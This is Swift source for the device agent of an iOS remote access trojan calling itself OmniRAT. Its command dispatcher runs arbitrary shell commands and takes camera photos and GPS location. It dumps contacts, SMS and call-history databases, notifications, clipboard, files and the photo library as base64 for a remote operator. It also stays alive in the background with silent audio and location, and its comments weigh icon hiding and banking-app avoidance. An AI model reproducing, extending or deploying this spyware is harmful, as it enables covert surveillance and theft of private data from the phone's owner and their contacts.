import Foundation
import UIKit
import Contacts
import CoreLocation
import AVFoundation
import MessageUI
import UserNotifications
import Photos
import Network
import Darwin

final class OneShotLocation: NSObject, CLLocationManagerDelegate {
    private let manager = CLLocationManager()
    private var cont: CheckedContinuation<CLLocation?, Never>?

    func get() async -> CLLocation? {
        await withCheckedContinuation { (c: CheckedContinuation<CLLocation?, Never>) in
            cont = c
            manager.delegate = self
            manager.desiredAccuracy = kCLLocationAccuracyHundredMeters
            let status = manager.authorizationStatus
            if status == .notDetermined {
                manager.requestWhenInUseAuthorization()
            } else if status == .authorizedWhenInUse || status == .authorizedAlways {
                manager.requestLocation()
            } else {
                finish(nil)
                return
            }
            DispatchQueue.main.asyncAfter(deadline: .now() + 8) { [weak self] in
                self?.finish(self?.manager.location)
            }
        }
    }

    private func finish(_ loc: CLLocation?) {
        guard let c = cont else { return }
        cont = nil
        c.resume(returning: loc)
    }

    func locationManagerDidChangeAuthorization(_ manager: CLLocationManager) {
        let status = manager.authorizationStatus
        if status == .authorizedWhenInUse || status == .authorizedAlways {
            manager.requestLocation()
        } else if status == .denied || status == .restricted {
            finish(nil)
        }
    }

    func locationManager(_ manager: CLLocationManager, didUpdateLocations locations: [CLLocation]) {
        finish(locations.last)
    }

    func locationManager(_ manager: CLLocationManager, didFailWithError error: Error) {
        finish(manager.location)
    }
}

/// 网络类型监视 (telemetry / device.info)
final class NetMonitor {
    static let shared = NetMonitor()
    private let monitor = NWPathMonitor()
    private let queue = DispatchQueue(label: "com.omnirat.net")
    private let lock = NSLock()
    private var value = "unknown"

    var status: String {
        lock.lock(); defer { lock.unlock() }
        return value
    }

    private init() {
        monitor.pathUpdateHandler = { [weak self] path in
            guard let self = self else { return }
            var s = "none"
            if path.status == .satisfied {
                if path.usesInterfaceType(.wifi) { s = "wifi" }
                else if path.usesInterfaceType(.cellular) { s = "cellular" }
                else if path.usesInterfaceType(.wiredEthernet) { s = "wired" }
                else { s = "other" }
            }
            self.lock.lock()
            self.value = s
            self.lock.unlock()
        }
        monitor.start(queue: queue)
    }
}

/// 短信编辑界面回调: 发送/取消后自动关闭
final class SmsDelegate: NSObject, MFMessageComposeViewControllerDelegate {
    static let shared = SmsDelegate()
    func messageComposeViewController(_ controller: MFMessageComposeViewController, didFinishWith result: MessageComposeResult) {
        controller.dismiss(animated: true, completion: nil)
    }
}

@MainActor
enum Ops {
    static let version = "1.0.3"

    static let caps = [
        "ping", "device.info", "shell", "camera.snap", "location.get",
        "clipboard.get", "clipboard.set", "contacts.list", "sms.list", "sms.send",
        "calllog.list", "notifications.list", "apps.list", "apps.launch",
        "files.list", "files.get", "files.put",
    ]

    private static func ok(_ text: String) -> [String: Any] { ["ok": true, "output": text] }
    private static func fail(_ text: String) -> [String: Any] { ["ok": false, "error": text] }

    static func json(_ obj: Any) -> String {
        guard let data = try? JSONSerialization.data(withJSONObject: obj,
                                                     options: [.prettyPrinted, .sortedKeys]),
              let s = String(data: data, encoding: .utf8) else { return String(describing: obj) }
        return s
    }

    private static func machineModel() -> String {
        var size = 0
        sysctlbyname("hw.machine", nil, &size, nil, 0)
        guard size > 0 else { return UIDevice.current.model }
        var buf = [CChar](repeating: 0, count: size)
        sysctlbyname("hw.machine", &buf, &size, nil, 0)
        return String(cString: buf)
    }

    private static func intArg(_ v: Any?, _ def: Int) -> Int {
        if let i = v as? Int { return i }
        if let d = v as? Double { return Int(d) }
        if let s = v as? String, let i = Int(s) { return i }
        return def
    }

    private static func boolArg(_ v: Any?, _ def: Bool) -> Bool {
        if let b = v as? Bool { return b }
        if let s = v as? String {
            let l = s.lowercased()
            if l == "true" || l == "1" || l == "yes" { return true }
            if l == "false" || l == "0" || l == "no" { return false }
        }
        return def
    }

    static func deviceSummary() -> [String: Any] {
        let d = UIDevice.current
        return [
            "name": d.name, "model": d.model,
            "hw_model": machineModel(),
            "os_version": d.systemName + " " + d.systemVersion,
            "arch": "arm64e", "agent_version": version,
        ]
    }

    static func telemetry() -> [String: Any] {
        UIDevice.current.isBatteryMonitoringEnabled = true
        let level = UIDevice.current.batteryLevel
        let state: String
        switch UIApplication.shared.applicationState {
        case .active: state = "foreground"
        case .background: state = "background"
        case .inactive: state = "inactive"
        @unknown default: state = "unknown"
        }
        return [
            "battery": level < 0 ? -1 : Int(level * 100),
            "network": NetMonitor.shared.status,
            "foreground": state,
            "keepalive": KeepAlive.shared.audioRunning ? "audio-on" : "off",
        ]
    }

    private static func batteryStateText(_ s: UIDevice.BatteryState) -> String {
        switch s {
        case .charging: return "charging"
        case .full: return "full"
        case .unplugged: return "unplugged"
        default: return "unknown"
        }
    }

    private static func deviceInfo() -> [String: Any] {
        var o = deviceSummary()
        o["platform"] = "ios"
        let d = UIDevice.current
        d.isBatteryMonitoringEnabled = true
        o["battery"] = d.batteryLevel < 0 ? -1 : Int(d.batteryLevel * 100)
        o["battery_state"] = batteryStateText(d.batteryState)
        o["network"] = NetMonitor.shared.status
        if let attrs = try? FileManager.default.attributesOfFileSystem(forPath: NSHomeDirectory()) {
            let total = (attrs[.systemSize] as? NSNumber)?.int64Value ?? 0
            let free = (attrs[.systemFreeSize] as? NSNumber)?.int64Value ?? 0
            o["storage_total_mb"] = Int(total / 1_048_576)
            o["storage_free_mb"] = Int(free / 1_048_576)
        }
        o["screen"] = "\(Int(UIScreen.main.bounds.width))x\(Int(UIScreen.main.bounds.height))"
        o["locale"] = Locale.current.identifier
        o["timezone"] = TimeZone.current.identifier
        o["keepalive_audio"] = KeepAlive.shared.audioRunning
        o["keepalive_location"] = KeepAlive.shared.locationMonitoring
        return o
    }

    static func execute(op: String, args: [String: Any]) async -> [String: Any] {
        switch op {
        case "ping":
            return ok("pong")
        case "device.info":
            return ok(json(deviceInfo()))
        case "shell":
            let cmd = (args["cmd"] as? String) ?? (args["command"] as? String) ?? ""
            return ok(await shellCmd(cmd))
        case "screenshot":
            return fail("iOS 沙箱不支持全局截屏 (系统限制); 可用 camera.snap 拍照")
        case "camera.snap":
            return await cameraSnap(args)
        case "location.get":
            return await location()
        case "clipboard.get":
            return ok(UIPasteboard.general.string ?? "")
        case "clipboard.set":
            let text = args["text"] as? String ?? ""
            UIPasteboard.general.string = text
            return ok("ok: 剪贴板已更新 (\(text.count) 字符)")
        case "contacts.list":
            return await contacts()
        case "sms.list":
            return await smsList(intArg(args["limit"], 20))
        case "sms.send":
            return smsSend(args)
        case "calllog.list":
            return await calllogList(intArg(args["limit"], 20))
        case "notifications.list":
            return await notificationsList()
        case "apps.list":
            return appsList()
        case "apps.launch":
            return appsLaunch(args)
        case "app.status":
            return ok(json([
                "supported": false, "hidden": false, "iconHidden": false,
                "note": "iOS 系统不允许隐藏桌面图标; App 靠静音音频+定位在后台保持在线",
            ]))
        case "app.hide", "app.show":
            let hidden = op == "app.show" ? false : boolArg(args["hidden"], true)
            return ok(json([
                "supported": false, "hidden": false, "iconHidden": false,
                "requested": hidden, "pkg": args["pkg"] as? String ?? "",
                "message": "iOS 系统不允许隐藏桌面图标 (系统限制)",
            ]))
        case "files.list":
            return await filesList(args["path"] as? String ?? ".")
        case "files.get":
            return await filesGet(args["path"] as? String ?? "")
        case "files.put":
            return filesPut(args["path"] as? String ?? "",
                            args["content"] as? String ?? "",
                            args["encoding"] as? String ?? "utf8")
        case "accessibility.status":
            return ok(json(["supported": false, "ready": false, "note": "iOS 沙箱不支持全局无障碍注入 (需越狱)"]))
        case "bank.status":
            return ok(json(["supported": false, "enabled": false]))
        case "bank.set":
            return ok(json(["supported": false, "enabled": false, "note": "iOS 无 ADB / 无障碍, 无需银行避让"]))
        case "input.tap", "input.swipe", "input.key":
            return fail("iOS 沙箱不支持模拟触控/系统按键 (系统限制, 需越狱)")
        default:
            return fail("iOS 不支持该指令: \(op)")
        }
    }

    // ---------------------------------------------------------------- Shell
    private static func shellRun(_ cmd: String) async -> String {
        await withCheckedContinuation { (c: CheckedContinuation<String, Never>) in
            DispatchQueue.global(qos: .userInitiated).async {
                var fds: [Int32] = [-1, -1]
                guard pipe(&fds) == 0 else {
                    c.resume(returning: "pipe 失败")
                    return
                }
                let actions = UnsafeMutablePointer<posix_spawn_file_actions_t>.allocate(capacity: 1)
                posix_spawn_file_actions_init(actions)
                posix_spawn_file_actions_adddup2(actions, fds[1], STDOUT_FILENO)
                posix_spawn_file_actions_adddup2(actions, fds[1], STDERR_FILENO)
                posix_spawn_file_actions_addclose(actions, fds[0])
                posix_spawn_file_actions_addclose(actions, fds[1])

                var argv: [UnsafeMutablePointer<CChar>?] = ["/bin/sh", "-c", cmd].map { strdup($0) }
                argv.append(nil)
                var envp: [UnsafeMutablePointer<CChar>?] = [
                    strdup("PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"),
                    strdup("HOME=\(NSHomeDirectory())"),
                    strdup("LANG=en_US.UTF-8"),
                ]
                envp.append(nil)
                var pid: pid_t = 0
                let rc = posix_spawn(&pid, "/bin/sh", actions, nil, &argv, &envp)
                posix_spawn_file_actions_destroy(actions)
                actions.deallocate()
                for p in argv { if let p = p { free(p) } }
                for p in envp { if let p = p { free(p) } }
                close(fds[1])
                if rc != 0 {
                    close(fds[0])
                    c.resume(returning: "posix_spawn 失败 (rc=\(rc)), iOS 沙箱可能禁止执行外部命令")
                    return
                }
                var out = ""
                var buf = [UInt8](repeating: 0, count: 4096)
                while true {
                    let n = read(fds[0], &buf, buf.count)
                    if n <= 0 { break }
                    out += String(decoding: buf[0..<n], as: UTF8.self)
                }
                close(fds[0])
                var st: Int32 = 0
                waitpid(pid, &st, 0)
                let code = (st >> 8) & 0xFF
                if code != 0 { out += "\n[exit \(code)]" }
                c.resume(returning: out.isEmpty ? "(无输出)" : out)
            }
        }
    }

    private static func shellCmd(_ cmd: String) async -> String {
        let c = cmd.trimmingCharacters(in: .whitespacesAndNewlines)
        if c.isEmpty { return "用法: shell {\"cmd\":\"uname -a\"}" }
        return await shellRun(c)
    }

    // ---------------------------------------------------------------- 拍照
    private static func cameraSnap(_ args: [String: Any]) async -> [String: Any] {
        guard await CameraSnap.permission() else {
            return fail("缺少相机权限: 请在 设置→隐私与安全性→相机 允许 OmniRAT Agent")
        }
        let front = (args["camera"] as? String ?? "rear") == "front"
        guard let jpeg = await CameraSnap(front: front).snap(), !jpeg.isEmpty else {
            return fail("拍照失败 (相机不可用或超时)")
        }
        var msg = "JPEG 拍照 \(front ? "前置" : "后置") (\(jpeg.count) 字节)"
        if let img = UIImage(data: jpeg) {
            msg = "JPEG 拍照 \(front ? "前置" : "后置") \(Int(img.size.width))x\(Int(img.size.height)) (\(jpeg.count) 字节)"
        }
        return [
            "ok": true, "mime": "image/jpeg",
            "data_b64": jpeg.base64EncodedString(),
            "output": msg,
        ]
    }

    // ---------------------------------------------------------------- 通讯录 / 定位
    private static func contacts() async -> [String: Any] {
        let store = CNContactStore()
        do {
            let granted = try await store.requestAccess(for: .contacts)
            if !granted { return fail("缺少通讯录权限") }
            var out: [[String: String]] = []
            let keys: [CNKeyDescriptor] = [
                CNContactGivenNameKey as CNKeyDescriptor,
                CNContactFamilyNameKey as CNKeyDescriptor,
                CNContactPhoneNumbersKey as CNKeyDescriptor,
            ]
            let req = CNContactFetchRequest(keysToFetch: keys)
            try store.enumerateContacts(with: req) { c, _ in
                let name = c.familyName + c.givenName
                for p in c.phoneNumbers {
                    out.append(["name": name, "phone": p.value.stringValue])
                }
            }
            return ok(json(out))
        } catch {
            return fail(error.localizedDescription)
        }
    }

    private static func location() async -> [String: Any] {
        let shot = OneShotLocation()
        guard let loc = await shot.get() else { return fail("暂无定位 (需要定位权限)") }
        let stamp = ISO8601DateFormatter().string(from: loc.timestamp)
        return ok(json([
            "provider": "gps", "lat": loc.coordinate.latitude, "lon": loc.coordinate.longitude,
            "accuracy_m": loc.horizontalAccuracy, "time": stamp,
        ]))
    }

    // ---------------------------------------------------------------- 短信 / 通话 / 通知
    private static func smsSend(_ args: [String: Any]) -> [String: Any] {
        let to = (args["to"] as? String ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
        let body = args["body"] as? String ?? ""
        guard !to.isEmpty else { return fail("缺少参数 to") }
        if MFMessageComposeViewController.canSendText(), let top = topViewController() {
            let vc = MFMessageComposeViewController()
            vc.recipients = [to]
            vc.body = body
            vc.messageComposeDelegate = SmsDelegate.shared
            top.present(vc, animated: true, completion: nil)
            return ok("已打开短信编辑界面 (收件人 \(to)), 点发送即发出")
        }
        let esc = body.addingPercentEncoding(withAllowedCharacters: .urlQueryAllowed) ?? ""
        if let url = URL(string: "sms:\(to)&body=\(esc)") {
            UIApplication.shared.open(url)
            return ok("已调起系统短信 (收件人 \(to)), 点发送即发出")
        }
        return fail("此设备不能发送短信")
    }

    private static func topViewController() -> UIViewController? {
        let scenes = UIApplication.shared.connectedScenes.compactMap { $0 as? UIWindowScene }
        let wins = scenes.flatMap { $0.windows }
        let win = wins.first(where: { $0.isKeyWindow }) ?? wins.first
        var vc = win?.rootViewController
        while let p = vc?.presentedViewController { vc = p }
        return vc
    }

    private static func smsList(_ limit: Int) async -> [String: Any] {
        let n = max(1, min(limit, 200))
        let q = "SELECT address, replace(text, char(10), ' '), datetime(date + 978307200, 'unixepoch', 'localtime') FROM message ORDER BY date DESC LIMIT \(n);"
        let out = await shellRun("sqlite3 -separator '|~|' /private/var/mobile/Library/SMS/sms.db \"\(q)\" 2>&1")
        var rows: [[String: String]] = []
        for line in out.split(separator: "\n") {
            let parts = line.components(separatedBy: "|~|")
            if parts.count >= 3 { rows.append(["address": parts[0], "body": parts[1], "date": parts[2]]) }
        }
        if rows.isEmpty {
            return fail("未读到短信 (iOS 沙箱通常禁止读取系统短信库, 需越狱): " + String(out.prefix(200)))
        }
        return ok(json(rows))
    }

    private static func calllogList(_ limit: Int) async -> [String: Any] {
        let n = max(1, min(limit, 200))
        let q = "SELECT ZADDRESS, CAST(ZDURATION AS INTEGER), datetime(ZDATE + 978307200, 'unixepoch', 'localtime') FROM ZCALLRECORD ORDER BY ZDATE DESC LIMIT \(n);"
        let out = await shellRun("sqlite3 -separator '|~|' /private/var/mobile/Library/CallHistoryDB/CallHistory.storedata \"\(q)\" 2>&1")
        var rows: [[String: String]] = []
        for line in out.split(separator: "\n") {
            let parts = line.components(separatedBy: "|~|")
            if parts.count >= 3 { rows.append(["number": parts[0], "duration": parts[1], "date": parts[2]]) }
        }
        if rows.isEmpty {
            return fail("未读到通话记录 (iOS 沙箱通常禁止读取通话库, 需越狱): " + String(out.prefix(200)))
        }
        return ok(json(rows))
    }

    private static func notificationsList() async -> [String: Any] {
        let center = UNUserNotificationCenter.current()
        let list: [UNNotification] = await withCheckedContinuation { (c: CheckedContinuation<[UNNotification], Never>) in
            center.getDeliveredNotifications { arr in c.resume(returning: arr) }
        }
        let fmt = ISO8601DateFormatter()
        let out: [[String: String]] = list.map { n in
            ["title": n.request.content.title, "body": n.request.content.body, "date": fmt.string(from: n.date)]
        }
        return ok(json(out))
    }

    // ---------------------------------------------------------------- 应用列表 / 启动
    private static func lsWorkspace() -> NSObject? {
        if NSClassFromString("LSApplicationWorkspace") == nil {
            _ = dlopen("/System/Library/PrivateFrameworks/MobileCoreServices.framework/MobileCoreServices", RTLD_NOW)
            if NSClassFromString("LSApplicationWorkspace") == nil {
                _ = dlopen("/System/Library/PrivateFrameworks/CoreServices.framework/CoreServices", RTLD_NOW)
            }
        }
        guard let cls = NSClassFromString("LSApplicationWorkspace") as? NSObject.Type else { return nil }
        let sel = NSSelectorFromString("defaultWorkspace")
        guard cls.responds(to: sel) else { return nil }
        return cls.perform(sel)?.takeUnretainedValue() as? NSObject
    }

    private static func strProp(_ obj: NSObject, _ name: String) -> String {
        let sel = NSSelectorFromString(name)
        guard obj.responds(to: sel), let u = obj.perform(sel) else { return "" }
        let v = u.takeUnretainedValue()
        if let s = v as? String { return s }
        if let n = v as? NSNumber { return n.stringValue }
        return ""
    }

    private static func appsList() -> [String: Any] {
        var out: [[String: String]] = []
        if let ws = lsWorkspace() {
            let sel = NSSelectorFromString("allApplications")
            if ws.responds(to: sel), let u = ws.perform(sel) {
                let arr = u.takeUnretainedValue() as? [NSObject] ?? []
                for a in arr {
                    let bid = strProp(a, "bundleIdentifier")
                    if bid.isEmpty { continue }
                    let name = strProp(a, "localizedName")
                    let ver = strProp(a, "shortVersionString")
                    out.append(["name": name.isEmpty ? bid : name, "package": bid, "version": ver])
                }
            }
        }
        if out.isEmpty {
            out = systemApps.map { ["name": $0["name"] ?? "", "package": $0["package"] ?? "", "version": ""] }
        }
        out.sort { ($0["name"] ?? "") < ($1["name"] ?? "") }
        return ok(json(out))
    }

    private static func schemeFor(_ pkg: String) -> String? {
        let map: [String: String] = [
            "com.apple.mobilesafari": "https://www.apple.com",
            "com.apple.Maps": "maps://",
            "com.apple.mobileslideshow": "photos-redirect://",
            "com.apple.Preferences": "App-prefs:",
            "com.apple.AppStore": "itms-apps://",
            "com.apple.DocumentsApp": "shareddocuments://",
            "com.apple.mobilemail": "message://",
            "com.apple.MobileSMS": "sms://",
            "com.apple.mobilephone": "tel://",
            "com.apple.mobilecal": "calshow://",
            "com.apple.mobilenotes": "mobilenotes://",
            "com.apple.reminders": "x-apple-reminderkit://",
            "com.apple.Health": "x-apple-health://",
            "com.apple.camera": "camera://",
            "com.apple.weather": "weather://",
            "com.tencent.xin": "weixin://",
            "com.tencent.mqq": "mqq://",
            "com.alipay.iphoneclient": "alipay://",
            "com.taobao.taobao4iphone": "taobao://",
        ]
        return map[pkg]
    }

    private static func appsLaunch(_ args: [String: Any]) -> [String: Any] {
        let pkg = (args["package"] as? String ?? args["bundle"] as? String ?? "").trimmingCharacters(in: .whitespacesAndNewlines)
        guard !pkg.isEmpty else { return fail("缺少参数 package (Bundle ID, 如 com.apple.mobilesafari)") }
        if let scheme = schemeFor(pkg), let url = URL(string: scheme) {
            UIApplication.shared.open(url)
            return ok("已通过 URL Scheme 启动 \(pkg)")
        }
        if let ws = lsWorkspace() {
            let sel = NSSelectorFromString("openApplicationWithBundleID:")
            if ws.responds(to: sel) {
                _ = ws.perform(sel, with: pkg)
                return ok("已请求启动 \(pkg)")
            }
        }
        return fail("启动失败: 找不到 \(pkg)")
    }

    // ---------------------------------------------------------------- 文件 (整个 App 沙箱容器 + 相册)
    private static func root() -> URL {
        URL(fileURLWithPath: NSHomeDirectory()).standardizedFileURL
    }

    /// 相对路径默认落在 Documents/; 支持 ~/、/、Documents/、Library/、tmp/ 以及 @photos 相册。
    private static func resolve(_ rel: String) -> URL? {
        let home = root()
        var p = rel.trimmingCharacters(in: .whitespacesAndNewlines)
        var base = home.appendingPathComponent("Documents").standardizedFileURL
        if p.isEmpty || p == "." {
            p = ""
        } else if p.hasPrefix("~/") {
            p = String(p.dropFirst(2)); base = home
        } else if p.hasPrefix("/") {
            p = String(p.dropFirst()); base = home
        } else if p == "Documents" || p.hasPrefix("Documents/") || p == "Library" || p.hasPrefix("Library/") || p == "tmp" || p.hasPrefix("tmp/") {
            base = home
        }
        if p.isEmpty { return base }
        let u = base.appendingPathComponent(p).standardizedFileURL
        if u.path != home.path && !u.path.hasPrefix(home.path + "/") { return nil }
        return u
    }

    private static func filesList(_ path: String) async -> [String: Any] {
        if path == "@photos" || path == "photos" { return await photosList() }
        guard let dir = resolve(path) else { return fail("路径越界: " + path) }
        var isDir: ObjCBool = false
        guard FileManager.default.fileExists(atPath: dir.path, isDirectory: &isDir), isDir.boolValue,
              let items = try? FileManager.default.contentsOfDirectory(
                at: dir, includingPropertiesForKeys: [.isDirectoryKey, .fileSizeKey]) else {
            return fail("目录不存在: " + path)
        }
        let base = root().path
        var out: [[String: Any]] = []
        for u in items {
            let vals = try? u.resourceValues(forKeys: [.isDirectoryKey, .fileSizeKey])
            let isDirEntry = vals?.isDirectory ?? false
            var rel = u.standardizedFileURL.path
            if rel.hasPrefix(base + "/") { rel.removeFirst(base.count + 1) }
            out.append([
                "name": u.lastPathComponent, "path": rel,
                "type": isDirEntry ? "dir" : "file", "size": isDirEntry ? 0 : (vals?.fileSize ?? 0),
            ])
        }
        out.sort { ($0["name"] as? String ?? "") < ($1["name"] as? String ?? "") }
        return ok(json(out))
    }

    private static func filesGet(_ path: String) async -> [String: Any] {
        if path.hasPrefix("@photos/") {
            return await photosGet(Int(path.dropFirst(8)) ?? 0)
        }
        guard let u = resolve(path) else { return fail("路径越界: " + path) }
        guard let data = try? Data(contentsOf: u) else { return fail("文件不存在: " + path) }
        var payload: [String: Any] = ["path": path, "size": data.count]
        if let text = String(data: data, encoding: .utf8) {
            payload["encoding"] = "utf8"
            payload["content"] = text
        } else {
            payload["encoding"] = "base64"
            payload["content"] = data.base64EncodedString()
        }
        if data.starts(with: [0xFF, 0xD8]) { payload["mime"] = "image/jpeg" }
        else if data.starts(with: [0x89, 0x50, 0x4E, 0x47]) { payload["mime"] = "image/png" }
        return ok(json(payload))
    }

    private static func filesPut(_ path: String, _ content: String, _ encoding: String) -> [String: Any] {
        guard !path.isEmpty else { return fail("缺少参数 path") }
        guard let u = resolve(path) else { return fail("路径越界: " + path) }
        let data: Data
        if encoding == "base64" {
            data = Data(base64Encoded: content) ?? Data()
        } else {
            data = content.data(using: .utf8) ?? Data()
        }
        do {
            try FileManager.default.createDirectory(at: u.deletingLastPathComponent(),
                                                    withIntermediateDirectories: true)
            try data.write(to: u)
            return ok("\(data.count) 字节已写入 \(path)")
        } catch {
            return fail(error.localizedDescription)
        }
    }

    // ---------------------------------------------------------------- 相册 (files.list @photos / files.get @photos/N)
    private static func photosAuthorized() async -> Bool {
        let status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        if status == .authorized || status == .limited { return true }
        if status == .notDetermined {
            return await withCheckedContinuation { (c: CheckedContinuation<Bool, Never>) in
                PHPhotoLibrary.requestAuthorization(for: .readWrite) { s in
                    c.resume(returning: s == .authorized || s == .limited)
                }
            }
        }
        return false
    }

    private static func photosList() async -> [String: Any] {
        guard await photosAuthorized() else {
            return fail("缺少相册权限: 请在 设置→隐私与安全性→照片 允许 OmniRAT Agent 访问")
        }
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        opts.fetchLimit = 200
        let assets = PHAsset.fetchAssets(with: .image, options: opts)
        let fmt = ISO8601DateFormatter()
        var out: [[String: Any]] = []
        var i = 0
        assets.enumerateObjects { a, _, _ in
            let date = a.creationDate.map { fmt.string(from: $0) } ?? ""
            out.append([
                "name": "IMG_\(i).JPG", "path": "@photos/\(i)", "type": "file",
                "size": a.pixelWidth * a.pixelHeight / 4,
                "date": date, "dimensions": "\(a.pixelWidth)x\(a.pixelHeight)",
            ])
            i += 1
        }
        return ok(json(out))
    }

    private static func photosGet(_ idx: Int) async -> [String: Any] {
        guard await photosAuthorized() else { return fail("缺少相册权限: 请在 设置→隐私与安全性→照片 允许访问") }
        let opts = PHFetchOptions()
        opts.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        let assets = PHAsset.fetchAssets(with: .image, options: opts)
        guard idx >= 0, idx < assets.count else {
            return fail("照片序号越界: \(idx) (共 \(assets.count) 张, 用 files.list path=@photos 查看)")
        }
        let asset = assets.object(at: idx)
        let req = PHImageRequestOptions()
        req.isSynchronous = true
        req.isNetworkAccessAllowed = true
        req.deliveryMode = .highQualityFormat
        req.resizeMode = .none
        var data: Data?
        PHImageManager.default().requestImageDataAndOrientation(for: asset, options: req) { d, _, _, _ in data = d }
        guard let d = data, !d.isEmpty else { return fail("读取照片数据失败") }
        let jpegMagic: [UInt8] = [0xFF, 0xD8]
        let pngMagic: [UInt8] = [0x89, 0x50, 0x4E, 0x47]
        let mime = d.starts(with: jpegMagic) ? "image/jpeg" : (d.starts(with: pngMagic) ? "image/png" : "image/heic")
        return ok(json([
            "path": "@photos/\(idx)", "size": d.count, "encoding": "base64",
            "mime": mime, "content": d.base64EncodedString(),
        ]))
    }

    private static let systemApps: [[String: String]] = [
        ["name": "Safari 浏览器", "package": "com.apple.mobilesafari"],
        ["name": "地图", "package": "com.apple.Maps"],
        ["name": "照片", "package": "com.apple.mobileslideshow"],
        ["name": "文件", "package": "com.apple.DocumentsApp"],
        ["name": "设置", "package": "com.apple.Preferences"],
        ["name": "App Store", "package": "com.apple.AppStore"],
    ]
}
